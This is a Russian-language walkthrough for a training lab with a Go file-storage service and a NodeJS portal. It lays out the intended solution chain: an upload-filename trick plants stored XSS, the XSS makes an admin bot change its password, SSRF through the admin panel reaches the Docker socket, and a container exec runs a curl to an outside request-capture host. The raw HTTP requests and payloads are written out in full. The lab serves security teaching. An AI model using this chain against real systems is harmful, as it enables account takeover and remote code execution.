# XSS-лаба

**Краткое описание:**

Лаба включает в себя 2 сервиса. Первый - сервис для хранения файлов картинок юзеров (реализованный немного костыльно) на **Golang**. Второй - портал с личным кабинетом на **NodeJS**. Подразумевается, что данные 2 сервиса являются субдоменами, поэтому при запуске нужно явно указать в **/etc/hosts** домены (**app.local, storage.app.local**)

**Сложность:**

* Medium

**Уязвимости:**

* XSS, SSRF, RCE

**Описание прохождения:**

На **storage-сервисе** есть реализация псевдослучайной генерации **filename** у картинок, встроенная в базовую функцию голанга **CreateTemp**. Т.е. при генерации конечного имени картинки будет создаваться что-то вроде: **"image.png12313133213312"**. Пробема функции заключается в том, что если указать **"*"** в любом месте имени файла, то весь аппендинг чисел будет идти именно в данное место. Костыль в данном моменте заключается в том, что у **Content-Type** задаётся сервером через маппинг расширения файла. Это создано для того, чтобы браузер не мог сам определить **Content-Type** по содержимому файлу и не было другого вектора **XSS**.

На портале можно зарегистрироваться и отправить любую ссылку админу. Т.к. картинки юзеров хранятся и заливаются через субдомен, мы можем посмотреть нашу базовую картинку по `http://storage.app.local:8000/uploads/default.jpg`. Попробуем изменить её с перехватом запроса через burp через клиентский интерфейс. Запрос от js полетит на `http://storage.app.local:8000/upload`. По предисловию к прохождению, поменяем имя файла на `a*.html` и вставим следующий payload:
```
POST /upload HTTP/1.1
Host: storage.app.local:8000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://app.local:3000/
Content-Type: multipart/form-data; boundary=---------------------------18759853713859595156560367665
Content-Length: 417
Origin: http://app.local:3000
Connection: keep-alive
Priority: u=0

-----------------------------18759853713859595156560367665
Content-Disposition: form-data; name="uploaded_data"; filename="a*.html"
Content-Type: text/plain

<script>fetch("http://app.local:3000/settings", {method: "POST",credentials: "include", headers:{'Content-Type':'application/x-www-form-urlencoded'},body:"password=123&image=null" })</script>
-----------------------------18759853713859595156560367665--
```
В ответ мы получим наш filename, а файл будет храниться в `/uploads/filename`. Копируем ссылку и вставляем боту, должно получить что-то такое: `http://storage.app.local:8000/uploads/a4110658860.html`. Отправляем боту ссылку через роут `/visit` на главном приложении:
```
POST /visit HTTP/1.1
Host: app.local:3000
User-Agent: Mozilla/5.0 (X11; Linux x86_64; rv:128.0) Gecko/20100101 Firefox/128.0
Accept: */*
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Referer: http://app.local:3000/profile
Content-Type: application/x-www-form-urlencoded
Content-Length: 74
Origin: http://app.local:3000
Connection: keep-alive
Cookie: connect.sid=s%3AbOTtlWrfc98ECzv0AMARQWkbrTUUg8il.zmqpaE3GOiVwH%2BCCbFcug4EvFCSW5zsnvA%2Fc8WfVLUQ
Priority: u=0

message=http://storage.app.local:8000/uploads/a4110658860.html
```
Бот переходит по ссылке, XSS срабатывает и меняет пароль. Теперь можно залогиниться через `admin:123` и получить админский функционал на `/admin`. Т.к. под капотом работает `superagent`, то мы можем обращаться к unix-сокетам, тем более у нас подключен `docker.sock`, поэтому имеет смысл достучаться до docker.sock. Посмотрим работающие контейнеры:

```
{
    "url":"http+unix://%2Fvar%2Frun%2Fdocker.sock/containers/json",
    "method": "GET",
    "body":""
}
```

Скопируем Id любого из них и создадим на него задачу:

```
{
    "url": "http+unix://%2Fvar%2Frun%2Fdocker.sock/containers/6be0dea0fa3ffd0d4250214e39a32e708dc094ca6f5ea57417ed952ef97b2c5d/exec",
    "method": "POST",
    "body":{
        "AttachStdin": false,
        "AttachStdout": true,
        "AttachStderr": true,
        "Cmd":[
            "/bin/sh",
            "-c",
            "curl https://g2xorw44.requestrepo.com/"
        ]
    }
}
```

Скопируем айди данной задачи в ответе и запустим:

```
{
    "url":"http+unix://%2Fvar%2Frun%2Fdocker.sock/exec/b66a0ba975582ec581841060f718833f62a91671b790705d2206bbcd97166195/start",
    "method": "POST",
    "body":""
}
```
